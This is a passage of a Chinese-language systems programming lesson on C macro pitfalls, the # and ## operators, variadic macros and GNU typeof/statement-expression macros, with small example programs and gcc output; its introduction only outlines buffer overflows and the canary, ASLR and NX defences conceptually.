# 巨集只是貼文字，字串函式不管大小 —— 巨集的陷阱與 GNU 擴充、條件編譯與 `IS_ENABLED`、標頭檔裡的 `static inline`、字串函式的陷阱、緩衝區溢位攻擊與三道防線

> 課程：[Linux 與系統程式系統化學習](../learning/課程目錄.md#linux-與系統程式系統化學習)｜第 ① 站第 12 課
> 日期：2026-12-01
> 情境：第 ① 站「C 補完」（第 9～12 課）的最後一課。教材 CS:APP 3.10（指標與緩衝區溢位、堆疊保護、ASLR、NX）；kernel 的 [`Documentation/process/coding-style.rst`](https://docs.kernel.org/process/coding-style.html) 第 12 節〈Macros, Enums and RTL〉、第 15 節〈The inline disease〉、第 21 節〈Conditional Compilation〉，以及 [`Documentation/process/deprecated.rst`](https://docs.kernel.org/process/deprecated.html)（`strcpy`、`strncpy`、`strlcpy` 為什麼不能用）。kernel 的標頭檔裡到處是巨集（`max`、`container_of`、`list_for_each_entry`、`IS_ENABLED`），讀不懂巨集就讀不懂 kernel；而 C 的字串函式不檢查大小，是緩衝區溢位攻擊的入口。
> 對應檔案：範例原始碼在 [`small-project/s1-12-preproc-safety/examples/`](../small-project/s1-12-preproc-safety/examples/)（進 git）；`IS_ENABLED`、`max`、`strscpy` 引自本機 `/usr/src/linux-hwe-7.0-headers-7.0.0-44/include/linux/`（kernel 標頭檔，系統檔案，不進 git）。
> 適用範圍：Ubuntu 24.04、x86-64、gcc 13.3、glibc 2.39。Ubuntu 的 gcc **預設**開了 `-fstack-protector-strong`、`-fPIE`／`-pie`、`-fcf-protection`，`-O1` 以上再加 `-D_FORTIFY_SOURCE=3`（本機用 `gcc -### ` 與 `gcc -dM -E` 實測）；別的發行版的預設值不一定一樣。`*** stack smashing detected ***` 這類訊息是 glibc 印的。

**一句話結論：巨集是前處理器做的「文字替換」，不懂 C 的運算順序、也不會只算一次，所以參數和整體都要加括號、多個敘述要包進 `do { … } while (0)`、有副作用的參數不能傳進去；GNU 的 `typeof` 加 statement expression `({ … })` 讓巨集能「每個參數只算一次」，能寫成函式的就寫成標頭檔裡的 `static inline`。型別檢查在編譯時做：`_Generic` 依型別選運算式、`__same_type` 算出兩個型別相不相容、`static_assert` 讓條件不成立時編譯失敗（kernel 的 `container_of`、`GENMASK` 都靠它）。條件編譯用 `#ifdef` 會讓沒選到的那段根本不被編譯，kernel 改用 `if (IS_ENABLED(CONFIG_X))`：兩邊都檢查，最佳化再把死掉的一邊刪掉。C 的字串函式不知道目的地有多大：`strcpy` 會寫爆、`strncpy` 截斷時不補 `'\0'`，要用 `snprintf`（回傳「本來要寫幾個」可以檢查截斷）或 kernel 的 `strscpy`。堆疊上的陣列寫爆時會蓋到返回位址，攻擊者就能讓 `ret` 跳到他要的地方；現在有三道防線：canary（`ret` 前檢查返回位址下面那 8 byte 有沒有被改）、ASLR（每次載入位址都不同，猜不到要跳去哪）、NX（堆疊不能執行，塞進去的機器碼跑不了）。**

---

## 目錄

- [一、本課在做什麼：kernel 的標頭檔一半是巨集](#一本課在做什麼kernel-的標頭檔一半是巨集)
- [二、巨集的四個陷阱](#二巨集的四個陷阱)
- [三、`#` 與 `##`：把參數變成字串、把兩段黏成一個名字](#三-與-把參數變成字串把兩段黏成一個名字)
- [四、GNU 擴充：`typeof`、statement expression、`__attribute__`](#四gnu-擴充typeofstatement-expression__attribute__)
- [五、條件編譯：`#ifdef` 與 kernel 的 `IS_ENABLED`](#五條件編譯ifdef-與-kernel-的-is_enabled)
- [六、標頭檔裡的函式：為什麼一定是 `static inline`](#六標頭檔裡的函式為什麼一定是-static-inline)
- [七、字串函式的陷阱](#七字串函式的陷阱)
- [八、緩衝區溢位：蓋掉返回位址，以及三道防線](#八緩衝區溢位蓋掉返回位址以及三道防線)
- [九、本課用到的工具、選項與完整清單](#九本課用到的工具選項與完整清單)
- [十、動手作業](#十動手作業)
- [自我測驗](#自我測驗)

---

## 一、本課在做什麼：kernel 的標頭檔一半是巨集

[第 1 課第二節](./hello.c怎麼變成能跑的程式-編譯的四個階段.md#二前處理include-只是複製貼上)看過編譯的第一個階段「前處理」：`#include` 把標頭檔整個貼進來，`#define` 的名字被換掉。[第 6 課〈include guard〉](./多檔案的C程式-標頭檔、static與extern、連結錯誤與make.md#include-guard同一個標頭檔被貼兩次)用過 `#ifndef`；[第 11 課第六節](./動態記憶體與鏈結串列-malloc與free、記憶體錯誤與ASan、指標的指標、list_head與container_of、goto清理.md#六kernel-的串列list_head-與-container_of)寫過 `container_of`、`list_for_each_entry` 這種長巨集。這一課把前處理器當成主角，回答五個問題：

1. **巨集為什麼常常算錯？** 它只是貼文字，不懂運算順序，也不會「先算好再傳」（第二、三節）。
2. **kernel 的 `max` 怎麼做到不會算錯？巨集怎麼知道引數的型別、型別不對時怎麼讓編譯失敗？** GNU 擴充的 `typeof` 與 `({ … })`；`__attribute__` 讓編譯器多幫你檢查；`_Generic`、`__same_type`、`static_assert` 做編譯期的型別檢查（第四節）。
3. **kernel 怎麼依設定編進或拿掉一段程式？** `#ifdef CONFIG_X` 與 `IS_ENABLED(CONFIG_X)` 的差別（第五節）。
4. **標頭檔裡要放小函式時，為什麼一定是 `static inline`？** 少了 `static` 或少了 `inline` 各會怎樣（第六節）。
5. **C 的字串函式哪裡不安全？寫爆了攻擊者能做什麼？現在有哪些防線？**（第七、八節）
   - 補充：為什麼這一課要特別講字串函式？它是後面「緩衝區溢位攻擊」的入口，而且寫 kernel 天天會碰到。分三點講。

     **一、根因：C 的字串函式不知道目的地有多大**

     ```text
     C 字串 = char 陣列 + '\0'
             │  傳進函式時陣列退化成 char *（第 3 課第三節）
             │  → 函式只拿到「從哪裡開始」，不知道目的地有多大
             ▼
     strcpy／strcat／sprintf／gets：照抄，抄到來源的 '\0' 為止
             │  來源比目的地長
             ▼
     寫超過陣列的結尾
             │
             ├─► 第 3 課教到這裡：寫到不能碰的分頁才 segfault，在那之前默默蓋掉別的資料
             │
             ▼  陣列在堆疊上
     蓋到同一個堆疊框裡的返回位址（第八節）
             │
             ▼
     函式 ret 時跳到「被寫進去的位址」→ 攻擊者可以控制程式往哪裡跑
     ```

     - [第 3 課第三節](./陣列、字串與指標運算-C不檢查邊界與用gdb找segfault.md#三陣列名稱什麼時候變成指標什麼時候不會)只講到「C 不檢查邊界，越界會 segfault」。這一課接著往下：**寫爆之後能被拿來做什麼**。字串函式就是最常見的寫爆方式，所以[第七節](#七字串函式的陷阱)講「怎麼寫爆、怎麼不寫爆」，[第八節](#八緩衝區溢位蓋掉返回位址以及三道防線)講「寫爆之後被利用、以及防線」。這兩節是一組，教材是 CS:APP 3.10。
     - 第八節的防線（canary、ASLR、NX、FORTIFY）都是**寫爆之後的補救**，而且只能讓程式結束。根本的解法是第七節：用知道目的地大小的函式，一開始就不寫爆。

     **二、kernel 實務：哪些函式不能用，kernel 有明文規定**

     - kernel 文件 [deprecated.rst](https://docs.kernel.org/process/deprecated.html) 把 `strcpy`、`strncpy`、`strlcpy` 列為不該用，要改用 `strscpy`。
     - 「把 X 換成 `strscpy`」是很常見的 kernel patch。之後讀 patch、寫 patch，都要知道這幾個函式差在哪：`strncpy` 不一定補 `'\0'`，`strlcpy` 會把 `src` 整個讀完。只會說「它比較安全」是不夠的。

     **三、為什麼放在「前處理器」這一課**

     - 這一課的定位是第 ① 站「C 補完」的最後一課：**前處理器＋安全的 C**。上第 ② 站進 kernel 之前，把 C 最危險的地方補完。
     - 兩個主題也有直接的關係：第七節的 FORTIFY，就是 glibc 的**標頭檔**在 `-O1` 以上把 `strcpy(name, …)` 換成 `__strcpy_chk(name, …, 8)`，靠的是前處理器加上編譯器知道 `name` 的大小。

主線位置：這是第 ① 站「C 補完」的最後一課。下一站（第 ② 站）開始進 kernel 的邊界：系統呼叫、行程、`fork`／`execve`。

---

## 二、巨集的四個陷阱

函式型巨集（function-like macro）的文法：

```text
#define 名字(參數1, 參數2, …)   替換的文字
```

- `名字` 和 `(` 之間**不能有空白**：`#define SQ (x) x*x` 會變成「`SQ` 換成 `(x) x*x`」的物件型巨集，`(x)` 成了替換文字的一部分。
- 替換的文字到行尾為止；要寫好幾行，就在每行最後加 `\`（反斜線後面不能有空白），前處理器把它們接成一行。
- 用的時候 `名字(引數)`，前處理器把替換文字裡的每個參數名換成**引數的原文**，然後把結果再掃一次，裡面還有巨集就繼續換。
  - 補充：引數是參數嗎？不是同一個東西，是同一個位置的兩端：**參數**（parameter）是定義時寫的名字，像佔位子的空格；**引數**（argument）是呼叫時實際放進去的東西。呼叫的時候，引數照順序一個對一個填進參數。

    ```text
    定義：  #define MAX( a ,  b )   ((a) > (b) ? (a) : (b))
                        │    │
                        │    │      ← a、b 是「參數」：定義裡的名字
                        │    │
    呼叫：  int m = MAX( i++ , j );
                        ───   ─
                        │     └──── 引數 2：j     → 填進參數 b
                        └────────── 引數 1：i++   → 填進參數 a
    ```

    函式也是一樣：

    ```text
    定義：  static int add(long x, long y) { … }     ← x、y 是參數
    呼叫：  add(3, n + 1);                           ← 3、n + 1 是引數
    ```

    C 標準也是這樣分：parameter 又叫 formal parameter（形式參數），argument 又叫 actual argument（實際引數）。第 5 課[第三節〈實驗：`frame.c`〉](./x86-64組合語言入門二-call與ret、堆疊框、參數與呼叫慣例.md#三call-與-ret用-gdb-一條一條走)`readelf` 輸出裡的 `DW_TAG_formal_parameter`，就是「參數」。

關鍵是「引數的原文」：前處理器不算 `1 + 2`，原封不動地把這 5 個字元貼進去。下面四個陷阱都是從這裡來的。看展開結果的方法是 `gcc -E`（只做前處理），加 `-P` 不印 `# 行號` 標記，比較好讀。

### 陷阱 ①：參數沒加括號、整體沒加括號

`square.c`（檔案：[`square.c`](../small-project/s1-12-preproc-safety/examples/macro/square.c)）完整原始碼，三種寫法的平方：

```c
#include <stdio.h>

#define SQ_BAD(x)	x * x
#define SQ_HALF(x)	(x) * (x)
#define SQ(x)		((x) * (x))

int main(void)
{
	printf("%d %d %d\n", SQ_BAD(1 + 2), SQ_HALF(1 + 2), SQ(1 + 2));
	printf("%d %d %d\n", 36 / SQ_BAD(3), 36 / SQ_HALF(3), 36 / SQ(3));
	return 0;
}
```

**執行：三種寫法只有最後一種兩行都對**

```sh
gcc -Wall -Wextra square.c -o square && ./square
```

```text
5 9 9
36 36 4
```

**`gcc -E -P`：展開後的樣子**

```sh
gcc -E -P square.c | tail -6
```

```text
int main(void)
{
 printf("%d %d %d\n", 1 + 2 * 1 + 2, (1 + 2) * (1 + 2), ((1 + 2) * (1 + 2)));
 printf("%d %d %d\n", 36 / 3 * 3, 36 / (3) * (3), 36 / ((3) * (3)));
 return 0;
}
```

- 第 1 行輸出的 `5`：`SQ_BAD(1 + 2)` 展開成 `1 + 2 * 1 + 2`，乘法先算，`1 + 2 + 2 = 5`。**參數沒加括號**，引數裡的運算子跟巨集裡的運算子混在一起。
- 第 2 行輸出的兩個 `36`：`36 / SQ_HALF(3)` 展開成 `36 / (3) * (3)`，`/` 和 `*` 同一級、由左往右，`36 / 3 * 3 = 36`。參數有括號了，但**整體沒加括號**，巨集外面的運算子（這裡的 `/`）跟巨集裡的運算子混在一起。
- 規則：**每個參數加括號、整個替換文字再加一層括號**，就是 `SQ` 的寫法。gcc 對這兩種錯都不警告（`-Wall -Wextra` 一行警告都沒有），因為展開後的程式在 C 語法上完全合法。

### 陷阱 ②：參數被算兩次

`twice.c`（檔案：[`twice.c`](../small-project/s1-12-preproc-safety/examples/macro/twice.c)）完整原始碼。`MAX` 的括號已經加滿了：

```c
#include <stdio.h>

#define MAX(a, b)	((a) > (b) ? (a) : (b))

static int calls;

static int next(void)
{
	calls++;
	return calls * 10;
}

int main(void)
{
	int i = 5, j = 3;
	int m = MAX(i++, j);

	printf("m = %d, i = %d\n", m, i);

	m = MAX(next(), 5);
	printf("m = %d, calls = %d\n", m, calls);
	return 0;
}
```

**執行：`i` 加了兩次，`next()` 被呼叫兩次**

```sh
gcc -Wall -Wextra twice.c -o twice && ./twice
```

```text
m = 6, i = 7
m = 20, calls = 2
```

**展開後**

```sh
gcc -E -P twice.c | grep "int m =\|m = (("
```

```text
 int m = ((i++) > (j) ? (i++) : (j));
 m = ((next()) > (5) ? (next()) : (5));
```

- `MAX(i++, j)`：`i++` 這段文字在展開結果裡出現**兩次**。比較時 `i++` 拿到 5、`i` 變 6；5 > 3 成立，走 `?` 後面那個 `(i++)`，拿到 6、`i` 變 7。所以 `m = 6`、`i = 7`，寫函式的話會是 `m = 5`、`i = 6`。（`?:` 的條件算完之後有一個順序點，所以這不是未定義行為，結果是確定的。）
- `MAX(next(), 5)`：比較時 `next()` 回傳 10，10 > 5 成立，又呼叫一次 `next()`，拿到 20。函式被多呼叫一次：如果它有副作用（印東西、讀硬體暫存器、拿鎖），問題比算錯值更大。
- 規則：**有副作用的引數（`++`、`--`、函式呼叫、`=`）不要傳給巨集**；或者讓巨集每個參數只算一次——那要用第四節的 GNU 擴充。

### 陷阱 ③：好幾個敘述的巨集，碰到沒加大括號的 `if`

`dowhile.c`（檔案：[`dowhile.c`](../small-project/s1-12-preproc-safety/examples/macro/dowhile.c)）完整原始碼。`RESET_BAD` 想把兩個欄位清成 0：

```c
#include <stdio.h>

#define RESET_BAD(p)	(p)->len = 0; (p)->used = 0

struct buf {
	int len;
	int used;
};

int main(int argc, char **argv)
{
	struct buf b = { 7, 1 };

	(void)argv;
	if (argc > 5)
		RESET_BAD(&b);
	printf("len = %d, used = %d\n", b.len, b.used);
	return 0;
}
```

**執行：條件不成立，`used` 卻被清掉了**

```sh
gcc -Wall -Wextra dowhile.c -o dowhile && ./dowhile
```

```text
dowhile.c: In function ‘main’:
dowhile.c:3:25: warning: macro expands to multiple statements [-Wmultistatement-macros]
    3 | #define RESET_BAD(p)    (p)->len = 0; (p)->used = 0
      |                         ^
dowhile.c:16:17: note: in expansion of macro ‘RESET_BAD’
   16 |                 RESET_BAD(&b);
      |                 ^~~~~~~~~
dowhile.c:15:9: note: some parts of macro expansion are not guarded by this ‘if’ clause
   15 |         if (argc > 5)
      |         ^~
len = 7, used = 0
```

**展開後**

```sh
gcc -E -P dowhile.c | grep -A2 "if (argc"
```

```text
 if (argc > 5)
  (&b)->len = 0; (&b)->used = 0;
 printf("len = %d, used = %d\n", b.len, b.used);
```

- 縮排騙人：`if` 只管它後面的**第一個敘述** `(&b)->len = 0;`，第二個敘述 `(&b)->used = 0;` 不管條件、一定會執行。所以沒給參數（`argc` 是 1）時 `len` 還是 7，`used` 卻變成 0。
- gcc 有抓到（`-Wmultistatement-macros`，`-Wall` 包含）：第 3 行的巨集展開成好幾個敘述，第 15 行那個 `if` 只管得到一部分。

**只加大括號也不行：碰到 `else` 就編譯錯誤**

`dowhile2.c`（檔案：[`dowhile2.c`](../small-project/s1-12-preproc-safety/examples/macro/dowhile2.c)）把巨集包進 `{ }`，並在 `if` 後面加 `else`：

```c
#include <stdio.h>

#define RESET_BRACE(p)	{ (p)->len = 0; (p)->used = 0; }

struct buf {
	int len;
	int used;
};

int main(int argc, char **argv)
{
	struct buf b = { 7, 1 };

	(void)argv;
	if (argc > 5)
		RESET_BRACE(&b);
	else
		puts("nothing to reset");
	printf("len = %d, used = %d\n", b.len, b.used);
	return 0;
}
```

```sh
gcc -Wall -Wextra dowhile2.c -o dowhile2; echo "exit=$?"
```

```text
dowhile2.c: In function ‘main’:
dowhile2.c:17:9: error: ‘else’ without a previous ‘if’
   17 |         else
      |         ^~~~
exit=1
```

- 第 16 行展開成 `{ (&b)->len = 0; (&b)->used = 0; };`：大括號後面還有使用者照習慣打的那個 `;`。`{ … }` 是一個敘述，`;` 又是一個**空敘述**，`if` 管的是 `{ … }`，接著出現空敘述，`if` 就結束了。輪到 `else` 時前面已經沒有 `if`，所以第 17 行報錯。
- 不寫那個 `;` 可以編過，但呼叫巨集時要記得「這個不能加分號」，跟函式長得不一樣，遲早有人加。

**`do { … } while (0)`：剛好吃掉後面那個分號**

`dowhile3.c`（檔案：[`dowhile3.c`](../small-project/s1-12-preproc-safety/examples/macro/dowhile3.c)）只把巨集換成：

```c
#define RESET(p)	do { (p)->len = 0; (p)->used = 0; } while (0)
```

（其餘跟 `dowhile2.c` 一樣，`RESET_BRACE` 全部換成 `RESET`。）

```sh
gcc -Wall -Wextra dowhile3.c -o dowhile3 && ./dowhile3 && ./dowhile3 a b c d e   # 先不給參數，再給 5 個參數
```

```text
nothing to reset
len = 7, used = 1
len = 0, used = 0
```

- `do 敘述 while (條件);` 語法上**本來就要一個分號結尾**，所以 `RESET(&b);` 展開成 `do { … } while (0);`，使用者打的 `;` 正好是它的結尾，整個是**一個**敘述，`if`／`else` 都管得到。
- `while (0)` 讓迴圈只跑一次；最佳化時連迴圈的樣子都不會留下。
- kernel 的規定（[coding-style 第 12 節](https://docs.kernel.org/process/coding-style.html#macros-enums-and-rtl)）原文：*"Macros with multiple statements should be enclosed in a do - while block"*。

### 陷阱 ④：巨集看起來像函式，其實不是

前三個陷阱的根因是同一個：**巨集不是函式**。總結兩者的差別：

| | 函式 | 函式型巨集 |
|---|---|---|
| 誰處理 | 編譯器 | 前處理器（編譯之前） |
| 引數 | 先算出值，再傳進去，**算一次** | 原文貼進去，出現幾次就算幾次 |
| 型別檢查 | 有（參數有型別） | 沒有（`SQ("abc")` 照樣展開，錯誤訊息出現在展開後的地方） |
| 在 gdb 裡 | 可以 `break`、`step` 進去 | 不存在，只看得到展開後的程式 |
| 好處 | 安全 | 能做函式做不到的事：拿「型別」或「名字」當參數（`container_of(ptr, type, member)`、第三節的 `##`）、`#` 把程式碼變字串、`sizeof` 陣列 |

所以 kernel 的規定（同一節）原文是 *"Generally, inline functions are preferable to macros resembling functions."*——函式能做的就寫成 `static inline` 函式（第六節），只有函式做不到的才寫巨集。

---

## 三、`#` 與 `##`：把參數變成字串、把兩段黏成一個名字

這兩個運算子**只能寫在巨集的替換文字裡**：

| 運算子 | 名字 | 做什麼 |
|---|---|---|
| `#參數` | 字串化（stringification） | 把引數的**原文**變成字串常數：`#expr` 碰到 `a * b` 變成 `"a * b"` |
| `左 ## 右` | 記號黏貼（token pasting） | 把兩邊黏成**一個**記號（token）：`name##_count` 碰到 `rx` 變成 `rx_count` |

`hash.c`（檔案：[`hash.c`](../small-project/s1-12-preproc-safety/examples/macro/hash.c)）完整原始碼：

```c
#include <stdio.h>

#define SHOW(expr)	printf(#expr " = %d\n", (expr))
#define STR(x)		#x
#define XSTR(x)		STR(x)
#define LIMIT		64

#define DEFINE_COUNTER(name)				\
	static int name##_count;			\
	static void name##_inc(void)			\
	{						\
		name##_count++;				\
	}

DEFINE_COUNTER(rx)
DEFINE_COUNTER(tx)

int main(void)
{
	int a = 6, b = 7;

	SHOW(a * b);
	SHOW(a + b * 2);
	printf("%s %s\n", STR(LIMIT), XSTR(LIMIT));

	rx_inc();
	rx_inc();
	tx_inc();
	printf("rx = %d, tx = %d\n", rx_count, tx_count);
	return 0;
}
```

**執行**

```sh
gcc -Wall -Wextra hash.c -o hash && ./hash
```

```text
a * b = 42
a + b * 2 = 20
LIMIT 64
rx = 2, tx = 1
```

**展開後**

```sh
gcc -E -P hash.c | grep -v "^$" | tail -14
```

```text
static int rx_count; static void rx_inc(void) { rx_count++; }
static int tx_count; static void tx_inc(void) { tx_count++; }
int main(void)
{
 int a = 6, b = 7;
 printf("a * b" " = %d\n", (a * b));
 printf("a + b * 2" " = %d\n", (a + b * 2));
 printf("%s %s\n", "LIMIT", "64");
 rx_inc();
 rx_inc();
 tx_inc();
 printf("rx = %d, tx = %d\n", rx_count, tx_count);
 return 0;
}
```

- **`SHOW`**：`#expr` 把 `a * b` 這段原文變成 `"a * b"`。兩個字串常數相鄰（`"a * b" " = %d\n"`），編譯器會把它們接成一個（C 的規定），所以 `printf` 拿到的格式是 `"a * b = %d\n"`。同一段程式碼既被印成文字、又被算出值。kernel 的 `BUILD_BUG_ON`、`WARN_ON` 這類巨集就是這樣把「哪個條件出錯」印出來的。
- **`STR(LIMIT)` 印出 `LIMIT`，`XSTR(LIMIT)` 印出 `64`**：規則是「接在 `#` 或 `##` 旁邊的參數，**不先展開**就直接用」。`STR(LIMIT)` 的 `x` 接在 `#` 旁邊，拿到的是原文 `LIMIT`。`XSTR(LIMIT)` 的 `x` 沒有接在 `#` 旁邊，所以 `LIMIT` 先被展開成 `64`，再傳給 `STR`，`STR(64)` 才變成 `"64"`。要把「巨集的值」變字串，就要這樣多包一層。kernel 的 `__stringify` 就是這個寫法（[`include/linux/stringify.h`](https://github.com/torvalds/linux/blob/v7.0/include/linux/stringify.h)）。
- **`DEFINE_COUNTER`**：`name##_count` 碰到 `rx` 黏成 `rx_count`，一行巨集產生一個變數和一個函式；`tx` 再產生一組。kernel 裡 `DEFINE_MUTEX(name)`、`DEFINE_PER_CPU(type, name)`、`module_init(fn)` 都是這種「用名字當參數、產生宣告」的巨集，**這件事函式做不到**。
- 巨集裡的多行用 `\` 接起來；`gcc -E` 的輸出裡它們變成一行。

### 可變參數巨集：`...`、`__VA_ARGS__` 與 `##__VA_ARGS__`

kernel 印訊息用的 `pr_info`、`pr_err` 都是巨集，而且引數個數不固定：`pr_info("start\n")` 一個，`pr_info("irq %d\n", n)` 兩個。巨集要怎麼接「不定個數」的引數？

文法：參數列最後寫 `...`，替換文字裡用 `__VA_ARGS__` 代表「`...` 接到的全部引數，連同中間的逗號，原文照貼」。

```text
#define 名字(固定參數, ...)   … __VA_ARGS__ …
```

`variadic.c`（檔案：[`variadic.c`](../small-project/s1-12-preproc-safety/examples/macro/variadic.c)）完整原始碼。`LOG` 用標準的 `__VA_ARGS__`，`LOG2` 前面多了 `##`，`pr_info` 照 kernel 的寫法（下面說明）：

```c
#include <stdio.h>

#define LOG(fmt, ...)		printf("[log] " fmt, __VA_ARGS__)
#define LOG2(fmt, ...)		printf("[log] " fmt, ##__VA_ARGS__)

#define pr_fmt(fmt)		"mydrv: " fmt
#define pr_info(fmt, ...)	printf(pr_fmt(fmt), ##__VA_ARGS__)

int main(void)
{
	int n = 3;

	LOG("n = %d\n", n);
#ifdef BAD
	LOG("start\n");
#endif
	LOG2("start\n");
	LOG2("n = %d, 2n = %d\n", n, n * 2);
	pr_info("probe ok, irq %d\n", 17);
	return 0;
}
```

**執行**

```sh
gcc -Wall -Wextra variadic.c -o variadic && ./variadic
```

```text
[log] n = 3
[log] start
[log] n = 3, 2n = 6
mydrv: probe ok, irq 17
```

**展開後**

```sh
gcc -E -P variadic.c | grep "printf(" | tail -4
```

```text
 printf("[log] " "n = %d\n", n);
 printf("[log] " "start\n");
 printf("[log] " "n = %d, 2n = %d\n", n, n * 2);
 printf("mydrv: " "probe ok, irq %d\n", 17);
```

- `LOG("n = %d\n", n)`：`fmt` 接到 `"n = %d\n"`，`...` 接到 `n`，`__VA_ARGS__` 換成 `n`。
- `LOG2("n = %d, 2n = %d\n", n, n * 2)`：`...` 接到兩個引數，`__VA_ARGS__` 換成 `n, n * 2`（中間的逗號也照貼）。
- `"[log] " fmt` 是兩個相鄰的字串常數，編譯器接成一個（跟第三節 `SHOW` 一樣）。所以 `fmt` 一定要是**字串常數**，不能是變數。

**`...` 什麼都沒接到時：只用 `__VA_ARGS__` 會多一個逗號**

```sh
gcc -Wall -Wextra -DBAD variadic.c -o variadic   # -DBAD 打開 LOG("start\n") 那一行
```

```text
variadic.c: In function ‘main’:
variadic.c:3:65: error: expected expression before ‘)’ token
    3 | #define LOG(fmt, ...)           printf("[log] " fmt, __VA_ARGS__)
      |                                                                 ^
variadic.c:15:9: note: in expansion of macro ‘LOG’
   15 |         LOG("start\n");
      |         ^~~
```

```sh
gcc -E -P -DBAD variadic.c | grep start
```

```text
 printf("[log] " "start\n", );
 printf("[log] " "start\n");
```

- 第 1 行是 `LOG("start\n")`：`__VA_ARGS__` 換成空的，但 `fmt` 後面那個逗號是替換文字自己寫的，還留著，變成 `printf(…, )`，語法錯誤。
- 第 2 行是 `LOG2("start\n")`：GNU 擴充規定，`, ##__VA_ARGS__` 在 `__VA_ARGS__` 是空的時候，**把前面那個逗號一起刪掉**。這是 `##` 的另一個用法，跟第三節的黏貼無關。
- C23 的標準寫法是 `__VA_OPT__(,)`：`...` 有接到東西時才放括號裡的逗號。本機實測 `printf("[log] " fmt __VA_OPT__(,) __VA_ARGS__)` 在 gcc 預設的 `-std=gnu17` 下可以用（`-std=c17 -pedantic` 會警告 `__VA_OPT__ is not available until C2X`）。kernel 照舊用 `##__VA_ARGS__`。
  - 補充：`__VA_OPT__(,)` 怎麼讀？`__VA_OPT__(內容)` 的意思是「**`...` 有接到東西，才放進括號裡的內容**」。`__VA_OPT__(,)` 括號裡的內容剛好就是一個逗號，所以要分兩層看：

    ```text
    __VA_OPT__(  ,  )
    ───────── ─── ─
        │      │  └─ 結束
        │      └──── 括號裡的「內容」：這裡只有一個逗號
        └─────────── 「...」有接到東西 → 換成內容；沒接到 → 換成空的
    ```

    再跟 `##` 的寫法對照。兩種寫法的差別在**逗號是誰寫的**：

    ```text
    GNU：   printf("[log] " fmt , ##__VA_ARGS__)
                                ▲
                                逗號是替換文字自己寫的；沒有引數時，## 把它刪掉

    C23：   printf("[log] " fmt __VA_OPT__(,) __VA_ARGS__)
                                ▲
                                替換文字本身沒寫逗號；有引數時，__VA_OPT__ 才放一個進來
    ```

    本機 `gcc -E` 實測，`LOG3` 用的是 C23 寫法（`#define LOG3(fmt, ...) printf("[log] " fmt __VA_OPT__(,) __VA_ARGS__)`；檔案：[`vaopt.c`](../small-project/s1-12-preproc-safety/examples/macro/vaopt.c)，`gcc -E -P -DSHOW_T vaopt.c` 看展開）：

    ```text
    LOG3("n = %d\n", n)    →  printf("[log] " "n = %d\n" , n);   ← 有引數：放逗號
    LOG3("start\n")        →  printf("[log] " "start\n" );       ← 沒引數：什麼都不放
    ```

    兩種寫法結果一樣。差別只在一個是 GNU 擴充，一個是 C23 標準，kernel 用的是前者。

    括號裡不一定要放逗號，可以放任何東西。例如 `#define T(x, ...) [x __VA_OPT__(has:) __VA_ARGS__]`：`T(a, 1, 2)` 展開成 `[a has: 1, 2]`，`T(a)` 展開成 `[a ]`。只是最常見的用途就是處理這個逗號。

**kernel 的 `pr_info`**（[`include/linux/printk.h` 第 583～584 行](https://github.com/torvalds/linux/blob/v7.0/include/linux/printk.h#L583-L584)，GPL-2.0）：

```c
#define pr_info(fmt, ...) \
	printk(KERN_INFO pr_fmt(fmt), ##__VA_ARGS__)
```

- 跟 `variadic.c` 的 `pr_info` 同一個結構：`##__VA_ARGS__` 讓 `pr_info("start\n")` 也能用。
- `KERN_INFO` 是一個字串常數（訊息等級），跟 `pr_fmt(fmt)` 相鄰接成一個格式字串。
- `pr_fmt(fmt)` 預設就是 `fmt`（[第 401 行](https://github.com/torvalds/linux/blob/v7.0/include/linux/printk.h#L401)）。驅動程式在 `#include` 之前先 `#define pr_fmt(fmt) KBUILD_MODNAME ": " fmt`，這個檔案的每一行訊息前面就自動加上模組名稱，`variadic.c` 的 `"mydrv: "` 就是模仿這個。
- 下面第四節〈`static_assert`〉會再看到 `##__VA_ARGS__`：kernel 用它讓錯誤訊息變成「可以不寫」的參數。

---

## 四、GNU 擴充：`typeof`、statement expression、`__attribute__`

kernel 不是用標準 C 寫的，是用「GNU C」：標準 C 加上 gcc 的擴充（kernel 的 `Makefile` 寫的是 `-std=gnu11`）。這一節看三個巨集最常用的擴充。

### 文法

| 擴充 | 文法 | 意思 |
|---|---|---|
| `typeof` | `typeof(運算式)`、`typeof(型別)` | 「這個運算式的型別」，可以用在宣告：`typeof(a) _a = (a);` 宣告一個跟 `a` 同型別的變數。**不會算**那個運算式（跟 `sizeof` 一樣）。C23 已經把它收進標準 |
| statement expression | `({ 敘述; 敘述; … 運算式; })` | 一段大括號包起來的敘述，**最後一個運算式的值**就是整個 `({ })` 的值。裡面可以宣告變數，範圍只在裡面 |
| `__auto_type` | `__auto_type x = 運算式;` | 型別照右邊推，等於 C23 的 `auto`；kernel 7.0 的 `max` 用的是 `auto` |

`-std=c99 -pedantic` 會把 `typeof` 當成一個沒宣告的函式（實測：`warning: implicit declaration of function ‘typeof’`），所以這些只有 gcc／clang 的 GNU 模式能用；gcc 預設就是 `-std=gnu17`。

### 實驗：每個參數只算一次的 `max`

`safemax.c`（檔案：[`safemax.c`](../small-project/s1-12-preproc-safety/examples/gnu/safemax.c)）完整原始碼。`main` 跟第二節的 `twice.c` 一模一樣，只是改用 `max`：

```c
#include <stdio.h>

#define MAX(a, b)	((a) > (b) ? (a) : (b))

#define max(a, b) ({				\
	typeof(a) _a = (a);			\
	typeof(b) _b = (b);			\
	(void)(&_a == &_b);			\
	_a > _b ? _a : _b;			\
})

static int calls;

static int next(void)
{
	calls++;
	return calls * 10;
}

int main(void)
{
	int i = 5, j = 3;
	int m = max(i++, j);

	printf("m = %d, i = %d\n", m, i);

	m = max(next(), 5);
	printf("m = %d, calls = %d\n", m, calls);
	return 0;
}
```

```sh
gcc -Wall -Wextra safemax.c -o safemax && ./safemax
```

```text
m = 5, i = 6
m = 10, calls = 1
```

- 跟 `twice.c` 的 `m = 6, i = 7`、`m = 20, calls = 2` 對照：這次跟函式一樣。`typeof(a) _a = (a);` 把引數**算一次**存進區域變數 `_a`，後面比較、回傳都只用 `_a`，`i++` 和 `next()` 在展開結果裡只出現一次。
- `({ … })` 的最後一個運算式 `_a > _b ? _a : _b;` 是整個巨集的值，所以 `int m = max(...)` 可以寫在 `=` 右邊。
- 為什麼要用 `typeof`、不直接寫 `int _a`？因為巨集不知道呼叫的人傳的是 `int`、`long` 還是 `double`；`typeof(a)` 讓 `_a` 跟引數同型別。
